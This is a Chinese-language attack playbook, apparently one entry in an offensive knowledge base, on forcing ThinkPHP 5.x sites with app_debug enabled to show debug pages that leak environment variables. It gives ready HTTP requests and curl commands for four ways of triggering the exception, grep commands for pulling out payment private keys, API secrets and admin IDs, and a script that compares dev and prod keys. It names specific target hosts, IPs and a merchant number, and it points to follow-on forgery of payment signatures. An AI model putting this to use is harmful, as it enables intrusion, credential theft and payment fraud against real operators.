# ThinkPHP 5.0.27 app_debug 开启 → 异常页 → 全量环境变量/密钥泄露

## 一句话
app_debug=true 时，ThinkPHP 的异常页不是"友好错误页"，而是把 **THINK/SERVER 常量表 + 整段 Environment Variables** 打进 HTML。
任选一条能触发未捕获异常的路径，就能零凭据把它整页拉下来。已实测三条触发路径，任一条通即可。

## 前置条件
- 目标为 ThinkPHP 5.x（本例实测 5.0.27；5.1 同理，异常模板与文案略有差异）
- `app_debug = true`（或 `APP_DEBUG=1`）—— 生产误配，最常见的成因
- 存在一个未认证可达的路由；参数名可从首页/前端 JS 的请求里抄，不必猜
- 无需账号、无需写操作，零副作用（只是让框架抛异常）
- 注意：**开发/测试子域同样适用，且往往比生产更松**（同一站群的 devapi/devimage/devh5 等逐个试）

## 触发 A（查询/表单参数数组化）
```http
GET /api/v1/index?page[]=1 HTTP/1.1
Host: TARGET
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: */*
```
→
```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8

<title>System Error</title>
... [0] InvalidArgumentException in Request.php line 1162
    variable type error：array
... ThinkPHP / V5.0.27 ...
```
响应体约 67~72 KB（api.st 67837 字节；devapi.st 71430 字节），后半段是常量表与 Environment Variables。

curl 版：
```bash
curl -sk --noproxy '*' --http1.1 'https://TARGET/api/v1/index?page[]=1' -o /tmp/dbg.html
curl -sk --noproxy '*' --http1.1 'https://TARGET/api/v1/index?page[]=2' -o /tmp/dbg2.html   # 复现性校验
wc -c /tmp/dbg.html /tmp/dbg2.html
```
POST 形态（部分路由只吃 body）：
```bash
curl -sk -X POST 'https://TARGET/api/v1/index' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'page[]=1'
```

## 触发 B（上传接口变体）：multipart 文件字段数组化
上传接口通常写成「字段名 file → think\File::getInfo()」。把字段名改成数组 `file[]`，框架会把数组塞进原本期望单个 File 对象的位置，直接抛 TypeError，同样进 Debug 页。
价值：当目标没有可喂数组的查询参数、或 GET 路由全 404 时，上传接口几乎总在、且常为零鉴权。

```http
POST /api/Wallet/upload HTTP/2
Host: TARGET
Content-Type: multipart/form-data; boundary=----B

------B
Content-Disposition: form-data; name="file[]"; filename="t1.png"
Content-Type: image/png

<1x1 PNG bytes>
------B--
```
→
```http
HTTP/2 500
Content-Type: text/html; charset=utf-8
Content-Length: 68107

<title>System Error</title>
... TypeError: think\File::getInfo() ... getInfo() on array
... Upload.php line 71 ... Upload.php line 38 ... Wallet.php line 589
... Environment Variables ...
```

curl 版：
```bash
# 任意本地真图即可；异常发生在取文件信息阶段，不依赖图片内容通过校验
curl -sS --noproxy '*' -D /tmp/h.txt -o /tmp/dbg_b.html \
  -X POST 'https://TARGET/api/Wallet/upload' \
  -F 'file[]=@t1.png;type=image/png'
head -1 /tmp/h.txt; wc -c /tmp/dbg_b.html
```
注意：字段名必须是 `file[]`。写成 `file` 且服务端接受时，拿到 200 + 图片 URL，那是**正常上传能力**，不是本 bug。

## 触发 C（免登录白名单动作 + 空对象属性访问）：连参数都不用畸形
最适合「路由全是 /index.php/<模块>/<控制器>/<动作>、参数都被强转」的业务型 TP5 站（如 FastAdmin）。
思路：框架的登录检查常常是「动作在白名单里就直接放行」，而动作方法体却默认 `$user` 已存在。

```http
POST /index.php/api/user/changemobile HTTP/2
Host: TARGET
Content-Type: application/x-www-form-urlencoded

mobile=19900000000&captcha=1
```
→
```http
HTTP/2 500
Content-Type: text/html; charset=utf-8
Content-Length: 66713

<title>System Error</title>
[8] ErrorException in User.php line 241
Trying to get property 'id' of non-object
... Environment Variables ...
```
判据链：
1. 同接口 **GET 无参** → 200 JSON（如 `{"code":0,"msg":"参数不正确",...}`）证明入口没有 token 中间件、请求确实未登录；
2. 带正常业务参数 POST → 500 Debug 页，异常是「取 null 的属性」，说明方法体假设已登录但没判空；
3. 页内出现 `application/<模块>/controller/<X>.php` 绝对路径与行号，可直接当读源码/定位其它动作的坐标。

怎么找这类动作：
- FastAdmin/TP5 常见后缀：`changemobile`、`changepwd`、`profile`、`binding`、`sendcode`、`upload`、`logout`、`index`（api 模块）；
- 从首页/APP 的公开接口抓包，挑那些「未登录也能进到业务逻辑」的 JSON 接口；
- 顺手 grep 响应里的 `in <X>.php line N`，逐行推还有哪些方法没判空。

## 触发 D（注册/业务接口的参数数组化，顺带确认主机角色）
同一站群常有多套入口：`/api/v1/index`、`/api/v1/register`、`/api/v1/my`。
```bash
# 注册路由：既是调试页触发点，也证明这台机就是免短信码注册面所在
curl -sS --noproxy '*' --http1.1 -o /tmp/reg.html -w '%{http_code} %{size_download}\n' \
  -X POST 'https://TARGET/api/v1/register' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'mobile[]=1&password=Abc12345x&smscode=1234'
# 鉴权路由同理
curl -sS --noproxy '*' --http1.1 -o /tmp/my.html -w '%{http_code} %{size_download}\n' \
  'https://TARGET/api/v1/my' -H 'token: x'     # 也可 token[]=x 走 query
```
→ 500 + 72 KB 级 System Error 页（调用栈指向 application/api/controller/V1.php）。

## 判据：这是 Debug 页，不是普通 500
四件事同时出现才算命中：
1. `Content-Type: text/html` + 体积万级（普通 500 通常几百字节）；
2. `<title>System Error</title>`，且含 `variable type error：array` / `getInfo() on array` / `Trying to get property ... of non-object` 一类框架原文；
3. 页内出现 `THINK_VERSION` / `SERVER_SOFTWARE` / `SCRIPT_FILENAME` 常量；
4. 页内出现字面量 `Environment Variables`，下面逐行 `[PHP_XXX] => value`。

只要第 4 条出现，危害等级直接按 critical 算 —— 这类配置下常驻的是支付/短信/云厂商的密钥。

## 数据收集命令
```bash
grep -aoE '\[(PHP|SERVER|ENV)_[A-Z0-9_]+ *\] *=> *.{0,160}' /tmp/dbg.html | sort -u
grep -aiE 'private_key|secret|api_key|app_id|password|token|admin_uid|server_addr|script_filename|db_host|public_account|withdrawal' /tmp/dbg.html
```
重点字段族：
- `PHP_*_PRIVATE_KEY` / `PHP_*_SECRET` / `PHP_*_API_KEY` / `PHP_*_APP_ID` —— 第三方支付、短信、云 API
- `PHP_ADMIN_ADMIN_UID` —— 直接给出后台账号 id，可用于后续弱凭据/访问控制验证定向
- `SERVER_ADDR` / `SCRIPT_FILENAME` / `SERVER_SOFTWARE` —— 内网地址、docroot 绝对路径、nginx 版本
- `PUBLIC_ACCOUNT_CARD_NUMBER` / `WITHDRAWAL_MINIMUM_AMOUNT` 一类业务字段 —— 对公账户与提现风控阈值
- `PHP_*_DB_*` / `MYSQL_*` —— 数据库地址与账号（若通过环境变量注入）

## 跨主机复用判断：开发实例是否持有生产密钥（dev == prod 比对法）
多机部署时，**开发/测试实例的 app_debug 页往往更容易打开，且常直接复用生产密钥**。拿到两台或多台的调试页后不必猜，直接按字节比对：

```python
#!/usr/bin/env python3
# 比对 dev 与 prod 调试页 export 里的同名凭据，判断是否为同一份
import re, hashlib
def env(path):
    t = open(path, 'rb').read().decode('utf-8', 'ignore')
    # 调试页形如：[PHP_YEEPAY_YEEPAY_PRIVATE_KEY] => -----BEGIN...
    return dict(re.findall(r'\[(?:PHP|ENV)_([A-Z0-9_]+)\s*\]\s*=>\s*([^\n<]*)', t))
a, b = env('dev.html'), env('prod.html')
for k in ('YEEPAY_YEEPAY_PRIVATE_KEY', 'YEEPAY_YEEPAY_PUBLIC_KEY',
          'YEEPAY_YEEPAY_ID', 'WALLET_USDT_API_SECRET'):
    va, vb = a.get(k, ''), b.get(k, '')
    eq = va == vb
    print(k, len(va), len(vb), 'equal', eq,
          'sha256', hashlib.sha256(va.encode()).hexdigest()[:16])
```
判读：
- `equal True` → 开发实例泄露的即生产可用密钥，直接按同库 id 726 去上游接口验活/查余额；此时「开发环境」不再是低危沙箱，危害等同生产。
- 只有 `_DOMAIN` / `_API_KEY` 指向 stage 的字段不同 → 那部分按 stage 项目单独评估，别把整页都当生产。
- 订单/前缀字段（如 `99SC_dev`）不同不代表密钥不同，密钥只看完整值或 sha256。

## 已确认资产面（同套代码多机部署）
| 主机 | 触发 | 结果 |
|---|---|---|
| api.st.xunying.co（172.17.2.84） | GET `?page[]=1` / POST `/api/Wallet/upload` 的 `file[]` | 500 Debug 页 67~68KB，含易宝 PKCS#8 RSA 私钥、AVATA/USDT 密钥、ADMIN_UID、内网 IP |
| adm.st.xunying.co（47.99.240.188 → 172.17.2.86） | POST `/index.php/api/user/changemobile`（免登录白名单） | 500 Debug 页 66713B，`User.php line 241`，含同一批支付/链上密钥、对公卡号（脱敏）与提现阈值 |
| devapi.st.xunying.co（开发实例） | GET `/api/v1/index?page[]=1`；POST `/api/v1/register`（`mobile[]=1`）；GET `/api/v1/my`（`token[]=x`） | 500 Debug 页 71430B / 72301B / 72234B，`V1.php`；含 PHP_YEEPAY_YEEPAY_PRIVATE_KEY(1624B)/PUBLIC_KEY、商户号 10090840548、PHP_WALLET_USDT_API_SECRET，**与 api.st 生产值 sha256 相同**；同时暴露 devimage/devh5 开发子域。注：`/admin.php`、`/index.php/admin/index/login` 均 404（nginx 548B），`/` 为 200/15B「官网筹备中」 |

同套代码换服务器后 app_debug 往往仍是开着的；拿到一台的泄露面后，把同站群的 adm/api/m/devapi/devimage/devh5 等子域逐台按同一手法打一遍，并用上面的比对脚本判断密钥是否同值。

## 影响（本例实测泄露面）
- 支付商户 PKCS#8 RSA 私钥（完整可导出，已脱敏）→ 可伪造商户签名/支付回调（落地用法见同库 id 726）
- 第三方 API_KEY/API_SECRET、USDT 支付 API_SECRET → 可直接调用其接口
- 默认管理员 UID、可提现阈值、对公收款卡号 → 业务侧定向与风控绕过规划
- 内网地址、代码绝对路径 `/www/wwwroot/<site>` → 横向与文件面侦察坐标
- 开发实例与生产密钥同值 → 打 dev 等于打 prod，可直接作为下游利用的凭据来源

## 失败原因（别在这条路上耗）
- `app_debug=false`：只剩统一错误页或 JSON `Server Error`，没有常量表与环境变量段。
  → 转同库 id 587 `thinkphp5-uncaught-typeerror-array-param-abs-path-disclosure`（只从 JSON msg 拿路径/类名/行号，low）。
- 参数进业务前被 `intval` / `(int)` 强转：数组变 1，静默通过，无异常。换参数名或换路由。
- 参数确实走 query 还是 body 不确定：两边都发；GET 不行就 POST。
- WAF 拦 `[` `]`：用 `%5B%5D`、`page%5B0%5D=1`，或把数组放进 JSON body（`{"page":[1]}`）。
- 路由 404：先从前端 bundle grep 真实路径（`/api/v1/...`、`/index.php/...`、`?s=`），再打。
- 上传变体被控制器 try/catch、或 nginx 层 413/400 拦掉 multipart：换更小的文件、换其它上传接口，不要直接判死。
- 免登录动作返回 200 正常业务或 401：说明该方法体内有判空/判登录，换别的白名单动作；别把 200 当"没触发"就放弃整条路线。
- 抛的是业务捕获后的自定义异常页：grep 不到 `think\` 与绝对路径就说明异常被接管，换下一个接口。
- 访问 `/admin.php` 404 不代表站没后台：本例 adm/api/devapi 的 404 是 nginx 默认页（548~146B），后台在别的入口或另机。

## 负面结论（已证否，别浪费时间）
- 同一台 adm.st.xunying.co 上 FastAdmin 的 `/ajax/lang`（CVE-2024-7928 任意文件读取）返回 nginx 404（146B），`/admin.php`、`/index.php/admin/index/login` 也是 404 → 该实例没有部署这个端点，**本机只有调试页信息泄露这一条**，不要按 CVE-2024-7928 去构造 lan 参数。
- devapi.st.xunying.co 的 `/admin.php`、`/index.php/admin/index/login` 同样 nginx 404（548B），`/` 是 200/15B 占位页 → 后台不在这台，别在这台继续找登录口。

## 相关条目
- id 587：同一"数组参数触发异常"手法，但目标是 JSON 异常处理器，只回显 msg 里的路径（low）。
- id 726：拿到本页泄露的易宝私钥后，用 YOP-RSA2048-SHA256 签名去 openapi.yeepay.com 验活/查余额的落地脚本。
- id 652 / id 662：AVATA 项目 Key/Secret 只读验活与写接口授权判定（本页 `PHP_AVATA_*` 的直接用法）。
- id 817：FastAdmin `api/user` 白名单动作 null 解引用 → app_debug 源码回显（触发 C 的源码级细节）。